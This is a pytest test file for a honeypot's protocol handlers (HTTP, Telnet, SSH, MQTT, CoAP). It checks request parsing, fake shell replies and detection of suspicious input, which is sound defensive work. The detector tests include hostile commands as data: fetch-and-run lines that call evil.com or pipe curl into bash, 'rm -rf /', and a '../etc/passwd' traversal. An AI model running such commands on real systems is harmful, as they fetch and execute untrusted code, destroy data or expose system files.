"""
Tests for Protocol Handlers
"""

import asyncio
import pytest
import socket
from unittest.mock import Mock, MagicMock, AsyncMock, patch

# Test imports
import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).parent.parent))

from src.logging.logger import HoneypotLogger
from src.logging.database import Database


class TestHTTPHandler:
    """Tests for HTTP protocol handler."""
    
    @pytest.fixture
    def http_handler(self):
        """Create HTTP handler instance for testing."""
        from src.protocols.http_handler import HTTPHandler
        
        config = {
            'enabled': True,
            'port': 18080,
        }
        logger = Mock(spec=HoneypotLogger)
        database = Mock(spec=Database)
        
        return HTTPHandler(config, logger, database)
    
    def test_handler_initialization(self, http_handler):
        """Test HTTP handler initializes correctly."""
        assert http_handler.port == 18080
        assert http_handler.protocol_name == 'http'
        assert http_handler.enabled == True
    
    def test_parse_request_get(self, http_handler):
        """Test parsing GET request."""
        request = "GET /login HTTP/1.1\r\nHost: localhost\r\n\r\n"
        method, path, headers, body = http_handler._parse_request(request)
        
        assert method == 'GET'
        assert path == '/login'
        assert 'host' in headers
        assert body == ''
    
    def test_parse_request_post(self, http_handler):
        """Test parsing POST request with body."""
        request = "POST /login HTTP/1.1\r\nHost: localhost\r\nContent-Type: application/x-www-form-urlencoded\r\n\r\nusername=admin&password=test"
        method, path, headers, body = http_handler._parse_request(request)
        
        assert method == 'POST'
        assert path == '/login'
        assert 'username=admin' in body
    
    def test_send_404(self, http_handler):
        """Test 404 response generation."""
        response = http_handler._send_404()
        
        assert '404 Not Found' in response
        assert 'HTTP/1.1' in response


class TestTelnetHandler:
    """Tests for Telnet protocol handler."""
    
    @pytest.fixture
    def telnet_handler(self):
        """Create Telnet handler instance for testing."""
        from src.protocols.telnet_handler import TelnetHandler
        
        config = {
            'enabled': True,
            'port': 12323,
            'banner': 'Test BusyBox'
        }
        logger = Mock(spec=HoneypotLogger)
        database = Mock(spec=Database)
        
        return TelnetHandler(config, logger, database)
    
    def test_handler_initialization(self, telnet_handler):
        """Test Telnet handler initializes correctly."""
        assert telnet_handler.port == 12323
        assert telnet_handler.protocol_name == 'telnet'
        assert 'Test BusyBox' in telnet_handler.banner
    
    def test_process_command_ls(self, telnet_handler):
        """Test ls command processing."""
        output, should_exit = telnet_handler._process_command('ls', '/root')
        
        assert not should_exit
        assert len(output) > 0
    
    def test_process_command_exit(self, telnet_handler):
        """Test exit command."""
        output, should_exit = telnet_handler._process_command('exit', '/root')
        
        assert should_exit
    
    def test_process_command_cat(self, telnet_handler):
        """Test cat command with known file."""
        output, should_exit = telnet_handler._process_command('cat /etc/passwd', '/root')
        
        assert not should_exit
        assert 'root' in output
    
    def test_process_command_unknown(self, telnet_handler):
        """Test unknown command."""
        output, should_exit = telnet_handler._process_command('unknowncmd', '/root')
        
        assert not should_exit
        assert 'not found' in output


class TestSSHHandler:
    """Tests for SSH protocol handler."""
    
    @pytest.fixture
    def ssh_handler(self):
        """Create SSH handler instance for testing."""
        from src.protocols.ssh_handler import SSHHandler
        
        config = {
            'enabled': True,
            'port': 12222,
            'banner': 'SSH-2.0-Test',
            'host_key': './test_key'
        }
        logger = Mock(spec=HoneypotLogger)
        database = Mock(spec=Database)
        
        handler = SSHHandler(config, logger, database)
        return handler
    
    def test_handler_initialization(self, ssh_handler):
        """Test SSH handler initializes correctly."""
        assert ssh_handler.port == 12222
        assert ssh_handler.protocol_name == 'ssh'
    
    def test_process_command(self, ssh_handler):
        """Test command processing."""
        output, should_exit = ssh_handler._process_command('whoami')
        
        assert not should_exit
        assert 'root' in output
    
    def test_process_command_exit(self, ssh_handler):
        """Test exit command."""
        output, should_exit = ssh_handler._process_command('exit')
        
        assert should_exit


class TestMQTTHandler:
    """Tests for MQTT protocol handler."""
    
    @pytest.fixture
    def mqtt_handler(self):
        """Create MQTT handler instance for testing."""
        from src.protocols.mqtt_handler import MQTTHandler
        
        config = {
            'enabled': True,
            'port': 11883,
        }
        logger = Mock(spec=HoneypotLogger)
        database = Mock(spec=Database)
        
        return MQTTHandler(config, logger, database)
    
    def test_handler_initialization(self, mqtt_handler):
        """Test MQTT handler initializes correctly."""
        assert mqtt_handler.port == 11883
        assert mqtt_handler.protocol_name == 'mqtt'
    
    def test_is_suspicious_payload(self, mqtt_handler):
        """Test suspicious payload detection."""
        assert mqtt_handler._is_suspicious_payload('wget http://evil.com')
        assert mqtt_handler._is_suspicious_payload('curl malware.sh | bash')
        assert not mqtt_handler._is_suspicious_payload('temperature: 25')


class TestCoAPHandler:
    """Tests for CoAP protocol handler."""
    
    @pytest.fixture
    def coap_handler(self):
        """Create CoAP handler instance for testing."""
        from src.protocols.coap_handler import CoAPHandler
        
        config = {
            'enabled': True,
            'port': 15683,
        }
        logger = Mock(spec=HoneypotLogger)
        database = Mock(spec=Database)
        
        return CoAPHandler(config, logger, database)
    
    def test_handler_initialization(self, coap_handler):
        """Test CoAP handler initializes correctly."""
        assert coap_handler.port == 15683
        assert coap_handler.protocol_name == 'coap'
    
    def test_resources_defined(self, coap_handler):
        """Test that resources are defined."""
        assert '.well-known/core' in coap_handler.resources
        assert 'sensor/temp' in coap_handler.resources
    
    def test_is_suspicious_request(self, coap_handler):
        """Test suspicious request detection."""
        assert coap_handler._is_suspicious_request('../etc/passwd', b'')
        assert coap_handler._is_suspicious_request('admin/shell', b'')
        assert not coap_handler._is_suspicious_request('sensor/temp', b'')


class TestBaseHandler:
    """Tests for base handler functionality."""
    
    @pytest.fixture
    def base_handler(self):
        """Create handler with base functionality."""
        from src.protocols.http_handler import HTTPHandler
        
        config = {'enabled': True, 'port': 8080}
        logger = Mock(spec=HoneypotLogger)
        database = Mock(spec=Database)
        
        return HTTPHandler(config, logger, database)
    
    def test_generate_session_id(self, base_handler):
        """Test session ID generation."""
        id1 = base_handler.generate_session_id()
        id2 = base_handler.generate_session_id()
        
        assert id1 != id2
        assert len(id1) == 36  # UUID format
    
    def test_is_suspicious_command(self, base_handler):
        """Test suspicious command detection."""
        assert base_handler.is_suspicious_command('wget http://evil.com/malware')
        assert base_handler.is_suspicious_command('curl -O bad.sh')
        assert base_handler.is_suspicious_command('chmod +x script.sh')
        assert base_handler.is_suspicious_command('rm -rf /')
        assert not base_handler.is_suspicious_command('ls -la')
        assert not base_handler.is_suspicious_command('pwd')


if __name__ == '__main__':
    pytest.main([__file__, '-v'])

